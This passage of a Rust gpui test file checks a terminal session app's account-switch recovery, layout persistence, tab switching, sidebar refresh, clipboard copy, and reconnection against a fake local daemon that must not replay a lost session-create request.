            assert_eq!(s.layout.tab_title(1), None);
            assert_eq!(s.layout.tab_title(2), Some("moved"));
        });
    });
}

#[gpui::test]
fn account_failure_recovery_holds_input_and_dismissed_notice_stays_dismissed(
    cx: &mut TestAppContext,
) {
    use krill_proto::input::Input;
    use krill_proto::screen::Msg as _;
    use krill_proto::usage::{AccountsSnapshot, SessionHandoff};
    let (view, cx) = open(cx, state_path("account-recovery"));
    let (ours, mut peer) = UnixStream::pair().unwrap();
    peer.set_read_timeout(Some(Duration::from_secs(2))).unwrap();
    let session = SessionId(91);
    let pane = layout_of(&view, cx).active_tab().focused;
    let mut failed = AccountsSnapshot::default();
    failed.details.supported = true;
    failed.details.handoffs.push(SessionHandoff {
        from: session,
        to: None,
        account_id: "selected".into(),
        error: Some("fixture failure".into()),
    });
    cx.update(|_, cx| {
        view.update(cx, |shell, cx| {
            shell.paths = None;
            shell.attach_test(pane, session, ours, cx);
            shell.layout.set_session(pane, session);
            let fixture = state_path("account-cancel-target");
            let paths = Paths {
                socket: fixture.join("run/krilld.sock"),
                holder: fixture.join("holder"),
                krilld: fixture.join("daemon"),
            };
            shell.live.get_mut(&pane).unwrap().target =
                Some(krill_app_core::hosts::HostTarget::local(paths.clone()));
            shell.paths = Some(paths);
            shell.link = Link::Up;
            shell.apply_accounts_snapshot(failed.clone(), cx);
            assert_eq!(shell.failed_account_input(), Some(session));
            assert!(shell.notice.is_some());
            shell
                .live
                .get_mut(&pane)
                .unwrap()
                .pane
                .input(b"held prompt\r", Now::get());
            shell.notice = None;
            shell.apply_accounts_snapshot(failed, cx);
            assert!(
                shell.notice.is_none(),
                "the same failed snapshot must not repeat a dismissed toast"
            );
            assert!(shell.live[&pane].pane.account_switching());
        });
    });
    cx.run_until_parked();
    assert!(cx.debug_bounds("account-continue-original").is_some());
    // A stale empty observation cannot authorize delivery or hide recovery.
    cx.update(|_, cx| {
        view.update(cx, |shell, cx| {
            let mut stale = AccountsSnapshot::default();
            stale.details.supported = true;
            shell.apply_accounts_snapshot(stale, cx);
            assert_eq!(shell.failed_account_input(), Some(session));
            assert!(shell.live[&pane].pane.account_switching());
        });
    });
    cx.run_until_parked();
    assert!(cx.debug_bounds("account-continue-original").is_some());
    // Only the acknowledged cancellation removes the failed handoff and releases typing.
    cx.update(|_, cx| {
        view.update(cx, |shell, cx| {
            let mut cancelled = AccountsSnapshot::default();
            cancelled.details.supported = true;
            let fixture = state_path("account-cancel-target");
            let paths = Paths {
                socket: fixture.join("run/krilld.sock"),
                holder: fixture.join("holder"),
                krilld: fixture.join("daemon"),
            };
            let target = krill_app_core::hosts::HostTarget::local(paths.clone());
            shell.live.get_mut(&pane).unwrap().target = Some(target.clone());
            shell.paths = Some(paths);
            shell.link = Link::Up;
            let cancel = account_input::Cancel {
                hold: shell.failed_account_hold().unwrap(),
                target,
                epoch: 0,
            };
            shell.finish_account_cancel(&cancel, cancelled, cx);
            assert_eq!(shell.failed_account_input(), None);
            assert!(!shell.live[&pane].pane.account_switching());
        });
    });
    let bytes = loop {
        let (kind, body) = ipc::read_frame(&mut peer).unwrap().unwrap();
        if kind == Input::KIND {
            break Input::decode(kind, &body).unwrap().bytes;
        }
    };
    assert_eq!(bytes, b"held prompt\r");
}

#[gpui::test]
fn pending_account_switch_can_be_cancelled_without_releasing_input_on_stale_observation(
    cx: &mut TestAppContext,
) {
    use krill_proto::input::Input;
    use krill_proto::screen::Msg as _;
    use krill_proto::usage::{AccountsSnapshot, SessionHandoff};
    let (view, cx) = open(cx, state_path("pending-account-recovery"));
    let (ours, mut peer) = UnixStream::pair().unwrap();
    peer.set_read_timeout(Some(Duration::from_secs(2))).unwrap();
    let session = SessionId(91);
    let pane = layout_of(&view, cx).active_tab().focused;
    let mut failed = AccountsSnapshot::default();
    failed.details.supported = true;
    failed.details.handoffs.push(SessionHandoff {
        from: session,
        to: None,
        account_id: "selected".into(),
        error: None,
    });
    cx.update(|_, cx| {
        view.update(cx, |shell, cx| {
            shell.paths = None;
            shell.attach_test(pane, session, ours, cx);
            shell.layout.set_session(pane, session);
            let fixture = state_path("account-cancel-target");
            let paths = Paths {
                socket: fixture.join("run/krilld.sock"),
                holder: fixture.join("holder"),
                krilld: fixture.join("daemon"),
            };
            shell.live.get_mut(&pane).unwrap().target =
                Some(krill_app_core::hosts::HostTarget::local(paths.clone()));
            shell.paths = Some(paths);
            shell.link = Link::Up;
            shell.apply_accounts_snapshot(failed.clone(), cx);
            assert!(shell.cancellable_account_hold().is_some());
            assert!(shell.notice.is_none());
            shell
                .live
                .get_mut(&pane)
                .unwrap()
                .pane
                .input(b"held prompt\r", Now::get());
            shell.notice = None;
            shell.apply_accounts_snapshot(failed, cx);
            assert!(
                shell.notice.is_none(),
                "the same failed snapshot must not repeat a dismissed toast"
            );
            assert!(shell.live[&pane].pane.account_switching());
        });
    });
    cx.run_until_parked();
    assert!(cx.debug_bounds("account-continue-original").is_some());
    // A stale empty observation cannot authorize delivery or hide recovery.
    cx.update(|_, cx| {
        view.update(cx, |shell, cx| {
            let mut stale = AccountsSnapshot::default();
            stale.details.supported = true;
            shell.apply_accounts_snapshot(stale, cx);
            assert!(shell.cancellable_account_hold().is_some());
            assert!(shell.live[&pane].pane.account_switching());
        });
    });
    cx.run_until_parked();
    assert!(cx.debug_bounds("account-continue-original").is_some());
    // Only the acknowledged cancellation removes the failed handoff and releases typing.
    cx.update(|_, cx| {
        view.update(cx, |shell, cx| {
            let mut cancelled = AccountsSnapshot::default();
            cancelled.details.supported = true;
            let fixture = state_path("account-cancel-target");
            let paths = Paths {
                socket: fixture.join("run/krilld.sock"),
                holder: fixture.join("holder"),
                krilld: fixture.join("daemon"),
            };
            let target = krill_app_core::hosts::HostTarget::local(paths.clone());
            shell.live.get_mut(&pane).unwrap().target = Some(target.clone());
            shell.paths = Some(paths);
            shell.link = Link::Up;
            let cancel = account_input::Cancel {
                hold: shell.cancellable_account_hold().unwrap(),
                target,
                epoch: 0,
            };
            shell.finish_account_cancel(&cancel, cancelled, cx);
            assert_eq!(shell.failed_account_input(), None);
            assert!(!shell.live[&pane].pane.account_switching());
        });
    });
    let bytes = loop {
        let (kind, body) = ipc::read_frame(&mut peer).unwrap().unwrap();
        if kind == Input::KIND {
            break Input::decode(kind, &body).unwrap().bytes;
        }
    };
    assert_eq!(bytes, b"held prompt\r");
}

/// 프로젝트 추가 대화상자는 연결된 원격 호스트를 실행 위치로 고르게 한다(Orca처럼).
#[gpui::test]
fn add_project_offers_connected_hosts(cx: &mut TestAppContext) {
    use krill_app_core::hosts::{HostId, HostStatus, RemoteHostSpec};

    let (view, cx) = open(cx, state_path("add-project-hosts"));
    let remote = HostId::Remote("studio".into());
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.host_statuses = vec![(
                RemoteHostSpec {
                    id: "studio".into(),
                    label: "Mac Studio".into(),
                    address: "owen@studio.local".into(),
                    port: None,
                    identity_file: None,
                    remote_socket: None,
                },
                HostStatus::Connected,
            )];
            s.launch_host = remote.clone();
            s.open_add_project(window, cx);
        });
    });
    cx.update(|window, cx| window.draw(cx).clear(cx));
    cx.run_until_parked();
    assert!(cx.debug_bounds("add-project-host-local").is_some());
    assert!(cx.debug_bounds("add-project-host-studio").is_some());
}

#[gpui::test]
fn persistence_burst_builds_one_snapshot_after_last_ui_request(cx: &mut TestAppContext) {
    let path = state_path("ui-layout-debounce");
    let (view, cx) = open(cx, path.clone());
    let before = view.update(cx, |shell, _| {
        shell.flush_layout();
        let before = shell.layout_save_requests.snapshots();
        for width in 220_u16..300 {
            shell.layout.sidebar_width = f32::from(width);
            shell.save();
        }
        assert_eq!(shell.layout_save_requests.snapshots(), before);
        before
    });
    cx.run_until_parked();
    cx.executor().advance_clock(persist::DELAY / 2);
    cx.run_until_parked();
    let bounds = layout::SavedWindowBounds {
        x: 71.,
        y: 83.,
        width: 1200.,
        height: 800.,
        mode: layout::SavedWindowMode::Maximized,
    };
    view.update(cx, |shell, _| {
        for width in 300_u16..380 {
            shell.layout.panel_width = f32::from(width);
            shell.save();
        }
        shell.layout.set_window_bounds(bounds);
        shell.save();
        assert_eq!(shell.layout_save_requests.snapshots(), before);
    });
    cx.run_until_parked();
    cx.executor().advance_clock(
        persist::DELAY
            .checked_sub(Duration::from_millis(1))
            .unwrap(),
    );
    cx.run_until_parked();
    view.read_with(cx, |shell, _| {
        assert_eq!(shell.layout_save_requests.snapshots(), before);
    });
    cx.executor().advance_clock(Duration::from_millis(1));
    cx.run_until_parked();
    view.read_with(cx, |shell, _| {
        assert_eq!(shell.layout_save_requests.snapshots(), before + 1);
        shell.flush_layout();
        assert_eq!(shell.layout_save_requests.snapshots(), before + 1);
        assert_eq!(Layout::load(&path).unwrap(), shell.layout);
        assert_eq!(shell.layout.window_bounds(), Some(bounds));
        assert_eq!(shell.layout.sidebar_width.to_bits(), 299_f32.to_bits());
        assert_eq!(shell.layout.panel_width.to_bits(), 379_f32.to_bits());
    });
}

#[gpui::test]
fn recent_tabs_reveal_last_selection_in_small_viewport(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("mru-viewport"));
    for _ in 0..34 {
        cx.simulate_keystrokes("cmd-t");
    }
    cx.simulate_resize(gpui::size(px(640.), px(480.)));
    cx.update(|window, _| window.set_rem_size(px(32.)));
    for _ in 0..34 {
        cx.simulate_keystrokes("ctrl-tab");
        cx.run_until_parked();
    }
    let selected = view.read_with(cx, |s, _| {
        s.layout.mru_order()[s.layout.mru_cursor().unwrap()]
    });
    let card = cx.debug_bounds("recent-tab-switcher").unwrap();
    let list = cx.debug_bounds("recent-tab-list").unwrap();
    assert_eq!(selected, 0, "34 MRU moves must select the oldest tab");
    let row = cx.debug_bounds("recent-tab-item-0").unwrap();
    assert!(
        card.size.width <= px(608.) && card.size.height <= px(448.),
        "{card:?}"
    );
    assert!(
        row.left() >= list.left()
            && row.right() <= list.right()
            && row.top() >= list.top()
            && row.bottom() <= list.bottom(),
        "selected {row:?} outside {card:?}"
    );
    assert!(view.read_with(cx, |s, _| s.recent_tab_scroll.offset().y) < px(0.));
}

#[gpui::test]
fn tab_close_modals_enter_scope_and_restore_terminal_focus(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("tab-close-focus"));
    let pane = layout_of(&view, cx).tabs()[0].focused;
    view.update(cx, |s, cx| {
        s.confirm_close_tab = Some(pane);
        cx.notify();
    });
    cx.run_until_parked();
    cx.update(|window, cx| assert!(view.read(cx).tab_dialog_focus.is_focused(window)));
    cx.simulate_keystrokes("escape");
    cx.run_until_parked();
    cx.update(|window, cx| {
        assert!(view.read(cx).confirm_close_tab.is_none());
        assert!(view.read(cx).focus.is_focused(window));
    });
    view.update(cx, |s, cx| {
        s.pending_running_close = Some((PendingRunningClose::Tab(pane), false));
        cx.notify();
    });
    cx.run_until_parked();
    cx.update(|window, cx| assert!(view.read(cx).tab_dialog_focus.is_focused(window)));
    cx.simulate_keystrokes("escape");
    cx.run_until_parked();
    cx.update(|window, cx| {
        assert!(view.read(cx).pending_running_close.is_none());
        assert!(view.read(cx).focus.is_focused(window));
    });
}

#[gpui::test]
fn settled_fresh_local_session_immediately_refreshes_and_focuses_sidebar(cx: &mut TestAppContext) {
    struct DynamicSource(std::sync::Mutex<sidebar::Snapshot>);
    impl sidebar::Source for DynamicSource {
        fn fetch(&self) -> std::io::Result<sidebar::Snapshot> {
            Ok(self.0.lock().unwrap().clone())
        }
    }

    let initial = sidebar::Snapshot {
        sessions: vec![sidebar::Session {
            id: SessionId(1),
            status: krill_proto::control::AgentStatus {
                agent: "claude".into(),
                state: krill_proto::control::AgentState::Working,
                ..krill_proto::control::AgentStatus::UNKNOWN
            },
            worktree: Some("/repo/old".into()),
            cwd: Some("/repo/old".into()),
            account: None,
        }],
        trees: [(
            PathBuf::from("/repo"),
            vec![PathBuf::from("/repo/old"), PathBuf::from("/repo/new")],
        )]
        .into(),
    };
    let source = std::sync::Arc::new(DynamicSource(std::sync::Mutex::new(initial)));
    let (view, cx) = open(cx, state_path("settled-focuses-sidebar"));
    let src_for_sidebar: std::sync::Arc<dyn sidebar::Source> = source.clone();
    view.update(cx, |s, cx| {
        s.sidebar.update(cx, |sb, cx| {
            sb.connect_source(src_for_sidebar, cx);
        });
    });
    cx.run_until_parked();

    // 처음에는 기존 세션(SessionId(1), /repo/old)이 활성 상태라고 가정한다.
    view.update(cx, |s, cx| {
        let pane = s.layout.focused().unwrap();
        s.layout.set_session(pane, SessionId(1));
        s.sync_focused_session(cx);
    });
    assert_eq!(
        view.read_with(cx, |s, cx| {
            s.sidebar
                .read(cx)
                .selected_worktree()
                .map(std::path::Path::to_path_buf)
        }),
        Some(PathBuf::from("/repo/old"))
    );

    // 데몬에 새 워크트리 세션(SessionId(2), /repo/new)이 생기고 칸에 settled로 연결된다.
    source.0.lock().unwrap().sessions.push(sidebar::Session {
        id: SessionId(2),
        status: krill_proto::control::AgentStatus::UNKNOWN,
        worktree: Some("/repo/new".into()),
        cwd: Some("/repo/new".into()),
        account: None,
    });
    let (ours, _theirs) = UnixStream::pair().unwrap();
    let reader = ours.try_clone().unwrap();
    let writer = pane::Writer::spawn(ours).unwrap();
    view.update(cx, |s, cx| {
        let pane = s.layout.focused().unwrap();
        s.live
            .entry(pane)
            .or_insert_with(|| Live::new(Task::ready(())));
        let next = s.settled(
            pane,
            Ok(Got::Live {
                session: SessionId(2),
                linked: Ok(pane::Linked {
                    reader,
                    writer,
                    instance: 1,
                    launch: None,
                    features: krill_proto::input::FEAT_INPUT,
                    search: false,
                }),
                prior_cold: None,
            }),
            cx,
        );
        assert!(matches!(next, Next::Read(_)));
    });
    // 1.5초 폴링 타이머를 기다리지 않아도 즉시 사이드바를 다시 읽어 새 워크트리로 선택이 옮겨간다.
    cx.run_until_parked();
    assert_eq!(
        view.read_with(cx, |s, cx| {
            s.sidebar
                .read(cx)
                .selected_worktree()
                .map(std::path::Path::to_path_buf)
        }),
        Some(PathBuf::from("/repo/new"))
    );
}

#[gpui::test]
fn settled_fresh_remote_session_immediately_refreshes_remote_host_sidebar(cx: &mut TestAppContext) {
    struct DynamicRemoteSource(std::sync::Mutex<sidebar::Snapshot>);
    impl sidebar::Source for DynamicRemoteSource {
        fn fetch(&self) -> std::io::Result<sidebar::Snapshot> {
            Ok(self.0.lock().unwrap().clone())
        }
    }

    let remote_host = krill_app_core::hosts::HostId::Remote("macmini".into());
    let initial = sidebar::Snapshot {
        sessions: vec![sidebar::Session {
            id: SessionId(10),
            status: krill_proto::control::AgentStatus::UNKNOWN,
            worktree: Some("/remote/wt".into()),
            cwd: Some("/remote/wt".into()),
            account: None,
        }],
        trees: [(PathBuf::from("/remote"), vec![PathBuf::from("/remote/wt")])].into(),
    };
    let source = std::sync::Arc::new(DynamicRemoteSource(std::sync::Mutex::new(initial)));
    let (view, cx) = open(cx, state_path("settled-remote-refreshes-sidebar"));
    let src_for_sidebar: std::sync::Arc<dyn sidebar::Source> = source.clone();
    view.update(cx, |s, cx| {
        s.sidebar.update(cx, |sb, cx| {
            sb.set_remote_host_source(
                "macmini",
                "Mac mini",
                krill_app_core::hosts::HostStatus::Connected,
                src_for_sidebar,
                cx,
            );
            sb.set_visible(false, cx);
        });
    });
    cx.run_until_parked();

    source.0.lock().unwrap().sessions.push(sidebar::Session {
        id: SessionId(11),
        status: krill_proto::control::AgentStatus::UNKNOWN,
        worktree: Some("/remote/wt".into()),
        cwd: Some("/remote/wt".into()),
        account: None,
    });
    let (ours, _theirs) = UnixStream::pair().unwrap();
    let reader = ours.try_clone().unwrap();
    let writer = pane::Writer::spawn(ours).unwrap();
    view.update(cx, |s, cx| {
        let pane = s.layout.focused().unwrap();
        s.layout.set_host(pane, remote_host.clone());
        s.live
            .entry(pane)
            .or_insert_with(|| Live::new(Task::ready(())));
        let next = s.settled(
            pane,
            Ok(Got::Live {
                session: SessionId(11),
                linked: Ok(pane::Linked {
                    reader,
                    writer,
                    instance: 1,
                    launch: None,
                    features: krill_proto::input::FEAT_INPUT,
                    search: false,
                }),
                prior_cold: None,
            }),
            cx,
        );
        assert!(matches!(next, Next::Read(_)));
    });
    cx.run_until_parked();
    assert!(
        view.read_with(cx, |s, cx| {
            s.sidebar
                .read(cx)
                .session_on(&remote_host, SessionId(11))
                .is_some()
        }),
        "fresh remote session settling on a pane must immediately refresh remote sidebar metadata"
    );
}

#[gpui::test]
fn alt_drag_block_selection_and_copy_clean_strip_tui_decorations(cx: &mut TestAppContext) {
    use krill_proto::screen::{Cell, Op, Revision, Seq, encode_update};
    let (view, cx) = open(cx, state_path("block-and-clean-copy"));
    let pane = layout_of(&view, cx).active_tab().focused;
    let (ours, _theirs) = UnixStream::pair().unwrap();
    let row = |t: &str| {
        t.chars()
            .map(|ch| Cell {
                ch,
                ..Cell::default()
            })
            .collect::<Vec<_>>()
    };
    view.update(cx, |s, cx| {
        s.attach_test(pane, krill_proto::SessionId(77), ours, cx);
        let ops = vec![
            Op::Reset { cols: 20, lines: 4 },
            Op::Line {
                line: 0,
                cells: row("| hello"),
            },
            Op::Line {
                line: 1,
                cells: row("| world"),
            },
        ];
        let frame = &encode_update(Revision(1), Seq(0), ops).unwrap()[0];
        let (k, b) = krill_proto::ipc::read_frame(&mut &frame[..])
            .unwrap()
            .unwrap();
        assert!(s.on_frame(pane, k, &b, cx));
    });
    cx.run_until_parked();
    let (bounds, cell) = cx.update(|_, cx| view.read(cx).live[&pane].painted.get());

    // 1) ⌥(Alt) + 드래그로 열 2..=6 사각형만 선택 후 일반 복사(⌘C).
    let start = point(
        bounds.origin.x + cell.width * 2.5,
        bounds.origin.y + cell.height * 0.5,
    );
    let end = point(
        bounds.origin.x + cell.width * 6.5,
        bounds.origin.y + cell.height * 1.5,
    );
    let alt = Modifiers {
        alt: true,
        ..Modifiers::default()
    };
    cx.simulate_mouse_down(start, MouseButton::Left, alt);
    cx.simulate_mouse_move(end, MouseButton::Left, alt);
    cx.simulate_mouse_up(end, MouseButton::Left, alt);
    cx.run_until_parked();
    cx.simulate_keystrokes("cmd-c");
    assert_eq!(
        cx.read_from_clipboard().and_then(|c| c.text()).as_deref(),
        Some("hello\nworld")
    );

    // 2) 전체 줄(0열부터)을 일반 드래그로 선택한 뒤 ⇧⌘C(CopyClean)로 깔끔하게 복사.
    let line0_start = point(
        bounds.origin.x + cell.width * 0.5,
        bounds.origin.y + cell.height * 0.5,
    );
    cx.simulate_mouse_down(line0_start, MouseButton::Left, Modifiers::default());
    cx.simulate_mouse_move(end, MouseButton::Left, Modifiers::default());
    cx.simulate_mouse_up(end, MouseButton::Left, Modifiers::default());
    cx.run_until_parked();
    cx.simulate_keystrokes("cmd-shift-c");
    assert_eq!(
        cx.read_from_clipboard().and_then(|c| c.text()).as_deref(),
        Some("hello\nworld")
    );
}

/// 가짜 krilld. 처음 `drop_first`개 연결은 핸드셰이크 전에 닫는다(데몬 교체·수용 한도 초과처럼). 그 뒤로는
/// List·Create·Attach에 답하고, `lose_first_create`면 첫 Create는 세션을 만든 뒤 답 없이 끊는다.
/// 화면 연결은 `Attached` 조금 뒤 닫아 칸이 아는 세션으로 다시 붙게 한다. 받은 제어 요청을 돌려준다.
fn transient_daemon(
    socket: &std::path::Path,
    drop_first: usize,
    lose_first_create: bool,
) -> Arc<std::sync::Mutex<Vec<krill_proto::control::Request>>> {
    use krill_proto::control::{Info, Reply, Request};
    use krill_proto::screen::Msg as _;
    use std::io::Write as _;
    let listener = std::os::unix::net::UnixListener::bind(socket).unwrap();
    let requests = Arc::new(std::sync::Mutex::new(Vec::new()));
    let seen = Arc::clone(&requests);
    std::thread::spawn(move || {
        let created = Arc::new(std::sync::Mutex::new(Vec::<u64>::new()));
        for (n, conn) in listener.incoming().enumerate() {
            let Ok(mut s) = conn else { return };
            if n < drop_first {
                continue;
            }
            let (seen, created) = (Arc::clone(&seen), Arc::clone(&created));
            std::thread::spawn(move || {
                let hello = krill_proto::ipc::ServerHello {
                    proto_min: krill_proto::ipc::PROTO_MIN,
                    proto_max: krill_proto::ipc::PROTO_MAX,
                    features: krill_proto::control::FEAT_CONTROL | krill_proto::screen::FEAT_SCREEN,
                    build: "test".into(),
                    instance_id: 1,
                };
                if s.write_all(&hello.encode().unwrap()).is_err() {
                    return;
                }
                let Ok(Some(_)) = krill_proto::ipc::read_frame(&mut s) else {
                    return;
                };
                while let Ok(Some((k, b))) = krill_proto::ipc::read_frame(&mut s) {
                    if k == krill_proto::screen::kind::ATTACH {
                        let attached = krill_proto::screen::Attached {
                            seq: krill_proto::screen::Seq(0),
                            revision: krill_proto::screen::Revision(0),
                        };
                        s.write_all(&attached.encode().unwrap()).ok();
                        // 칸이 붙기를 마칠 때까지 열어 둔다(macOS는 닫힌 피어의 setsockopt를 EINVAL로 거부한다).
                        std::thread::sleep(Duration::from_millis(100));
                        return;
                    }
                    let Ok(request) = Request::decode(k, &b) else {
                        return;
                    };
                    seen.lock().unwrap().push(request.clone());
                    let reply = match request {
                        Request::List => Reply::Sessions(
                            created
                                .lock()
                                .unwrap()
                                .iter()
                                .map(|&id| Info {
                                    session: SessionId(id),
                                    pid: 1,
                                    status: None,
                                })
                                .collect(),
                        ),
                        Request::Create(_) => {
                            let mut created = created.lock().unwrap();
                            let id = 41 + u64::try_from(created.len()).unwrap();
                            created.push(id);
                            if lose_first_create && id == 41 {
                                return;
                            }
                            Reply::Created {
                                session: SessionId(id),
                                pid: 1,
                            }
                        }
                        _ => Reply::Failed(krill_proto::control::Failure::BadRequest),
                    };
                    if s.write_all(&reply.encode().unwrap()).is_err() {
                        return;
                    }
                }
            });
        }
    });
    requests
}

fn creates(requests: &std::sync::Mutex<Vec<krill_proto::control::Request>>) -> usize {
    requests
        .lock()
        .unwrap()
        .iter()
        .filter(|r| {
            matches!(
                r,
                krill_proto::control::Request::Create(_)
                    | krill_proto::control::Request::Resume { .. }
            )
        })
        .count()
}

/// 보이는 칸을 가짜 데몬에 붙이고, 칸 재시도 타이머(최대 500ms)를 `rounds`번 흘린다.
fn run_pane_against(
    view: &Entity<Shell>,
    cx: &mut VisualTestContext,
    dir: &std::path::Path,
    rounds: usize,
    ready: impl Fn(&Shell) -> bool,
) {
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.paths = Some(Paths {
                socket: dir.join("k.sock"),
                holder: dir.join("missing-holder"),
                krilld: dir.join("missing-krilld"),
            });
            s.sync(cx);
        });
    });
    // Socket workers use real time, while retry timers use the simulated clock.
    // Observe completion before testing repeated disconnects: eight simulated
    // ticks are not evidence that a real handshake has finished on a CI host.
    let deadline = std::time::Instant::now() + Duration::from_secs(20);
    loop {
        cx.run_until_parked();
        if view.read_with(cx, |shell, _| ready(shell)) {
            break;
        }
        assert!(
            std::time::Instant::now() < deadline,
            "pane fixture did not settle: {:?}",
            view.read_with(cx, |shell, _| (
                shell.layout_loading,
                shell
                    .layout
                    .focused()
                    .and_then(|pane| shell.layout.session(pane)),
                shell
                    .live
                    .values()
                    .filter_map(|live| live.error.clone())
                    .collect::<Vec<_>>()
            ))
        );
        // Pump both clocks without pretending the socket worker has completed.
        std::thread::sleep(Duration::from_millis(10));
        cx.executor().advance_clock(Duration::from_millis(50));
    }
    for _ in 0..rounds {
        // The daemon uses real socket threads. Give them this retry interval before
        // advancing the simulated clock; otherwise eight ticks can finish before
        // the first handshake runs on a busy CI host.
        let tick = std::time::Instant::now() + Duration::from_millis(500);
        loop {
            cx.run_until_parked();
            if std::time::Instant::now() >= tick {
                break;
            }
            std::thread::sleep(Duration::from_millis(1));
        }
        cx.executor().advance_clock(Duration::from_millis(500));
    }
    cx.run_until_parked();
}

/// Actorjin(Windows): 업데이트 직후 데몬이 연결을 핸드셰이크 전에 닫아("unexpected end of file") 빈 터미널이 됐다.
/// 요청을 보내기 전의 끊김은 저절로 다시 붙어 세션을 하나만 만든다.
#[gpui::test]
fn pane_recovers_after_transient_daemon_eof_with_one_session(cx: &mut TestAppContext) {
    let layout = state_path("transient-eof");
    let dir = layout.parent().unwrap().to_path_buf();
    std::fs::create_dir_all(&dir).unwrap();
    let requests = transient_daemon(&dir.join("k.sock"), 3, false);
    let (view, cx) = open(cx, layout);
    let pane = layout_of(&view, cx).active_tab().focused;
    run_pane_against(&view, cx, &dir, 8, |shell| {
        shell.layout.session(pane) == Some(SessionId(41))
            && shell
                .live
                .get(&pane)
                .is_some_and(|live| live.error.is_none())
    });
    assert_eq!(layout_of(&view, cx).session(pane), Some(SessionId(41)));
    assert_eq!(creates(&requests), 1);
    cx.update(|_, cx| {
        let s = view.read(cx);
        assert!(s.outcome_unknown.is_empty());
        assert_eq!(s.live.get(&pane).and_then(|l| l.error.clone()), None);
    });
}

/// Actorjin(Windows): Create를 보낸 뒤 답을 잃으면 데몬이 세션을 만들었을 수 있다. 같은 Create를 저절로 다시
/// 보내지 않고(PTY 중복), 다시 보내는 버튼도 없이 사이드바에서 기존 세션을 확인하라는 문구를 보인다.
#[gpui::test]
fn lost_create_reply_is_not_replayed(cx: &mut TestAppContext) {
    let layout = state_path("lost-create");
    let dir = layout.parent().unwrap().to_path_buf();
    std::fs::create_dir_all(&dir).unwrap();
    let requests = transient_daemon(&dir.join("k.sock"), 0, true);
    let (view, cx) = open(cx, layout);
    let pane = layout_of(&view, cx).active_tab().focused;
    run_pane_against(&view, cx, &dir, 8, |shell| {
        shell.outcome_unknown.contains_key(&pane)
    });
    let unconfirmed = Some(text::START_UNCONFIRMED.get());
    let error = |cx: &mut VisualTestContext| {
        cx.update(|_, cx| view.read(cx).live.get(&pane).and_then(|l| l.error.clone()))
    };
    assert_eq!(creates(&requests), 1, "lost Create must not be replayed");
    assert_eq!(layout_of(&view, cx).session(pane), None);
    assert_eq!(error(cx).as_deref(), unconfirmed);
    cx.update(|_, cx| assert!(view.read(cx).outcome_unknown.contains_key(&pane)));
    let restart: &'static str = format!("restart-{}", pane.get()).leak();
    assert!(cx.debug_bounds(restart).is_none(), "no one-click replay");

    // 칸이 숨었다 다시 보여 IO 태스크를 새로 띄워도 만들지 않고 같은 안내를 보인다.
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.live.remove(&pane);
            s.sync(cx);
        });
    });
    for _ in 0..4 {
        cx.executor().advance_clock(Duration::from_millis(500));
        cx.run_until_parked();
    }
    assert_eq!(creates(&requests), 1);
    assert_eq!(error(cx).as_deref(), unconfirmed);
}

/// 재개 응답을 잃은 옛 화면은 재렌더·조회 후에도 안내를 유지하고, 중복 재개 버튼을 노출하지 않는다.
#[gpui::test]
fn uncertain_cold_session_keeps_guidance_on_read_only_refresh(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("uncertain-cold-refresh"));
    let pane = layout_of(&view, cx).active_tab().focused;
    let (ours, _peer) = UnixStream::pair().unwrap();
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.attach_test(pane, SessionId(42), ours, cx);
            s.outcome_unknown
                .insert(pane, text::START_UNCONFIRMED.get().into());
            s.cold(
                pane,
                SessionId(42),
                krill_proto::control::Cold {
                    screen: Vec::new(),
                    history: Vec::new(),
                },
                cx,
            );
        });
    });
    cx.run_until_parked();
    cx.update(|_, cx| {
        assert_eq!(
            view.read(cx).live[&pane].error.as_deref(),
            Some(text::START_UNCONFIRMED.get())
        );
    });
    let restart: &'static str = format!("restart-{}", pane.get()).leak();
    assert!(cx.debug_bounds(restart).is_none());
}

#[gpui::test]
fn jump_remote_search_routes_colliding_ids_and_refreshes_connected_snapshots(
    cx: &mut TestAppContext,
) {
    use krill_app_core::hosts::{HostId, HostStatus};
    use krill_proto::control::AgentStatus;
    use std::sync::atomic::{AtomicUsize, Ordering};

    struct Memory {
        snapshot: sidebar::Snapshot,
        reads: Arc<AtomicUsize>,
    }
    impl sidebar::Source for Memory {
        fn fetch(&self) -> std::io::Result<sidebar::Snapshot> {
            self.reads.fetch_add(1, Ordering::Relaxed);
            Ok(self.snapshot.clone())
        }
    }
    let snapshot = |title: &str| sidebar::Snapshot {
        sessions: vec![sidebar::Session {
            id: SessionId(7),
            status: AgentStatus {
                title: Some(title.into()),
                ..AgentStatus::UNKNOWN
            },
            worktree: Some("/srv/repo/wt".into()),
            cwd: Some("/srv/repo/wt/subdir".into()),
            account: None,
        }],
        trees: [(
            "/srv/repo".into(),
            vec!["/srv/repo/wt".into(), "/srv/repo/empty".into()],
        )]
        .into(),
    };
    let (view, cx) = open(cx, state_path("jump-host-collision"));
    let reads = Arc::new(AtomicUsize::new(0));
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.sidebar.update(cx, |sb, cx| {
                sb.connect_source(
                    Arc::new(Memory {
                        snapshot: snapshot("Local task"),
                        reads: reads.clone(),
                    }),
                    cx,
                );
                for id in ["studio", "laptop"] {
                    sb.set_remote_snapshot_for_test(
                        id,
                        HostStatus::Connected,
                        snapshot("Remote task"),
                        cx,
                    );
                }
            });
            let pane = s.layout.focused().unwrap();
            s.layout.set_session(pane, SessionId(7));
        });
    });
    cx.run_until_parked();
    let reads_before = reads.load(Ordering::Relaxed);
    cx.simulate_keystrokes("cmd-j");
    cx.run_until_parked();
    cx.simulate_input("studio");
    cx.run_until_parked();
    cx.update(|_, cx| {
        let s = view.read(cx);
        let p = s.jump.as_ref().unwrap().0.read(cx);
        let items = p.matches().collect::<Vec<_>>();
        assert!(!items.is_empty());
        assert_eq!(items[0].host, HostId::Remote("studio".into()));
        assert!(
            !items[0].is_current_tab,
            "local id collision does not mark remote current"
        );
    });
    assert_eq!(
        reads.load(Ordering::Relaxed),
        reads_before,
        "typing uses cached snapshots"
    );
    cx.simulate_keystrokes("enter");
    cx.run_until_parked();
    let studio_pane = layout_of(&view, cx).active_tab().focused;
    assert_eq!(
